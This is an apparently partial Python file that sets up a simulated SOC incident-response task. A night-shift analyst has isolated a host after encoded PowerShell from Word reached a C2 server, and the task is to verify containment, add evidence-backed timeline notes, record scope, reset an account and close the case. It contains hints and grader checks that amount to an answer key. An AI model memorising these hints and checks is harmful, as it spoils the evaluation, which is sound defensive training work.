        log("L-K09", T(15, 0, 0), "EDR", "ws-finance-07", "no powershell child processes running; no new outbound connections since isolation", event="health"),
    ]
    build(state, assets=assets, logs=logs, accounts=[account("a.chen", "finance analyst")],
          services=[service("customer-db", "Customer database", "critical", hosts=["db01"])],
          iocs=[{"type": "ip", "value": C2_IP, "threat": "C2", "confidence": "high"}, {"type": "domain", "value": C2_DOM, "threat": "C2", "confidence": "high"}],
          alerts=[alert("AL-1102", "Suspicious PowerShell spawned by Office", "high", "ws-finance-07", C2_IP)],
          goal=("Finish the case from the night shift", "The previous analyst contained the host and escalated, then went off shift. Verify the containment held, finish the "
                "case so it stands on its own, and close it only when the closure criteria are met."))
    # the previous shift's work, recorded exactly as if the analyst had done it through the console
    state["seen_logs"] = ["L-K01"]
    a = state["alerts"][0]
    seq = cw.journal(state, "disposition", alert_id="AL-1102", disposition="true_positive", attack_type="malware_c2", evidence=["L-K01"])
    a.update(disposition="true_positive", attack_type="malware_c2", evidence=["L-K01"], rationale="Word spawned encoded PowerShell", disposition_seq=seq,
             status="escalated", acknowledged=True)
    iseq = cw.journal(state, "escalate", alert_id="AL-1102", incident_id="INC-1001", severity="high", owner="ir-tier2")
    state["incidents"] = [{"id": "INC-1001", "title": a["title"], "alert_id": "AL-1102", "asset": "ws-finance-07", "severity": "high", "owner": "ir-tier2",
                           "status": "open", "evidence": ["L-K01"], "opened_seq": iseq}]
    state["assets"][0]["quarantined"] = True
    cw.journal(state, "isolate_host", target="ws-finance-07", via="night-shift")
    state["blocked_ips"] = [C2_IP]
    cw.journal(state, "block_ip", target=C2_IP)
    cw.journal(state, "case_open", case_id="CASE-1001", alert_ids=["AL-1102"])
    nseq = cw.journal(state, "case_note", case_id="CASE-1001", evidence=[])
    state["cases"] = [{"id": "CASE-1001", "title": "PowerShell from Word on ws-finance-07", "status": "open", "alert_ids": ["AL-1102"], "alert_id": "AL-1102",
                       "notes": [{"seq": nseq, "time": T(14, 25), "text": "Isolated the host and blocked the C2 IP. Handing over.", "evidence": []}],
                       "scope": {"hosts": [], "accounts": [], "iocs": []}, "created": T(14, 22)}]
    cw.recompute_services(state)


def _closure_case(state: dict):
    case = next((c for c in state.get("cases", []) if "AL-1102" in c.get("alert_ids", [])), None)
    if not case:
        return False, "the case is missing"
    return True, ""


def _case_closed_late(state: dict):
    case = next((c for c in state.get("cases", []) if "AL-1102" in c.get("alert_ids", [])), {})
    inc = incident_for(state, "AL-1102")
    if case.get("status") != "closed":
        return False, "the case is still open"
    if (case.get("closure") or {}).get("resolution") != "contained":
        return False, "the case was closed with a resolution that does not match the evidence"
    if inc.get("status") != "closed":
        return False, "the incident is still open"
    verify = seq_of(state, "search")
    if not verify or case["closure"]["seq"] < verify or (inc.get("closure") or {}).get("seq", 0) < verify:
        return False, "the case was closed before you verified containment with a search"
    return True, ""


register(
    "soc-case-timeline-closure",
    title="SOC Tier-2: Finish and Close an Incident Case Properly",
    ticket="You inherit INC-1001 / CASE-1001 from the night shift: the host is isolated and the C2 blocked, but the case has one vague note, no scope and no verification. Check that the "
           "containment held, complete the case timeline with evidence, record the scope, reset the exposed account, and close the incident and the case.",
    setup=_setup_closure,
    tasks=[
        ("verify", "Verify the containment held: retrieve the post-isolation firewall and EDR lines",
         "Search firewall and EDR for ws-finance-07 after the isolation time; the denied attempts and the clean process list are your proof.",
         found(["L-K07", "L-K09"], "the post-isolation verification lines")),
        ("timeline", "Add timeline notes that each cite evidence for initial access, command-and-control, and post-containment verification",
         "A note needs what you saw and the log line ids behind it. Add one per phase to CASE-1001.",
         case_notes(3, evidence_any=[_K_INIT, _K_C2, _K_VERIFY], alerts={"AL-1102"})),
        ("scope", "Record the case scope (the host, the account and the indicators) and reset the credentials of the account that ran the PowerShell",
         "Scope: ws-finance-07, a.chen, and the C2 address and domain. The malicious process ran as a.chen.",
         all_of(scope_is(lambda c: "AL-1102" in c.get("alert_ids", []), {"ws-finance-07"}, accounts={"a.chen"}, iocs=[C2_IP, C2_DOM]),
                credentials_reset("a.chen", or_disabled=True))),
        ("close", "Close INC-1001 and then the case as contained, with summaries, after the verification and the notes are in place",
         "The engine refuses to close a case with no notes, an undispositioned alert or an open incident: close the incident first.",
         all_of(case_notes(3, evidence_any=[_K_INIT, _K_C2, _K_VERIFY], alerts={"AL-1102"}), _case_closed_late)),
    ],
    constraints=[keep_hosts("db01", "dc01"), no_outage()],
    limitations=["The night shift's actions are seeded into the journal as if done through the console; a real hand-over would be read from the ticket history."],
)
